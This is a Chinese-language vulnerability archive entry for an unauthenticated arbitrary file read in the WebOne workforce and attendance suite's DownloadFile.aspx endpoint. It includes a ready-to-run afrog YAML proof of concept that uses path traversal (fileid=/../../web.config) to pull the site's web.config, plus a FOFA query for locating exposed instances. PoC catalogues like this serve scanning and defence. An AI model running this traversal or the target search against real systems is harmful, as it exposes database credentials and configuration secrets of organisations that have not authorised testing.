---
title: 'webone-downloadfile-fileread: WebOne劳动力与考勤管理套件DownloadFile.aspx任意文件读取漏洞'
cve: ''
severity: 中危
type: ''
vendor: ''
product: WebOne劳动力与考勤管理套件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/webone-downloadfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/0VBOVMTwvLqR4zbfwNHlK5LIO1qZdRaThhddacbw9N9TiWk0mYC5eds1ZRe1_8fP8YReEGbtw1x9knNujXdsZ2tgOTydi6iOPuJHqP_EjUBsEXgXSq0Dt5355MbFx3mait7RxU6z6KuXsEFRXP5GIYq7Vg6Zrh9MwKtOCedr
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# webone-downloadfile-fileread: WebOne劳动力与考勤管理套件DownloadFile.aspx任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0VBOVMTwvLqR4zbfwNHlK5LIO1qZdRaThhddacbw9N9TiWk0mYC5eds1ZRe1_8fP8YReEGbtw1x9knNujXdsZ2tgOTydi6iOPuJHqP_EjUBsEXgXSq0Dt5355MbFx3mait7RxU6z6KuXsEFRXP5GIYq7Vg6Zrh9MwKtOCedr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WebOne劳动力与考勤管理套件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WebOne劳动力与考勤管理软件的/webForms/Download/DownloadFile.aspx接口存在任意文件读取漏洞，未经身份验证的攻击者可以通过该漏洞获取数据库敏感信息fofa："劳动力管理软件平台"

## PoC

```yaml
id: webone-downloadfile-fileread

info:
  name: WebOne劳动力与考勤管理套件DownloadFile.aspx任意文件读取漏洞
  author: avic123
  severity: medium
  verified: true
  description: |
    WebOne劳动力与考勤管理软件的/webForms/Download/DownloadFile.aspx接口存在任意文件读取漏洞，未经身份验证的攻击者可以通过该漏洞获取数据库敏感信息
    fofa："劳动力管理软件平台"
  reference:
    - https://cn-sec.com/archives/4237742.html
  tags: webone,fileread
  created: 2025/08/26

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /webForms/Download/DownloadFile.aspx?fileid=/../../web.config&flag=report
    expression: response.status == 200 && response.body.bcontains(b'xml version=')&& response.body.bcontains(b'publicKeyToken=')
expression: r0()
```

独立文件：[`pocs/2025/2025_webone-downloadfile-fileread-webone劳动力与考勤管理套件downloadfile-aspx任意文件读取漏洞.yaml`](../../pocs/2025/2025_webone-downloadfile-fileread-webone劳动力与考勤管理套件downloadfile-aspx任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/webone-downloadfile-fileread.yaml
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
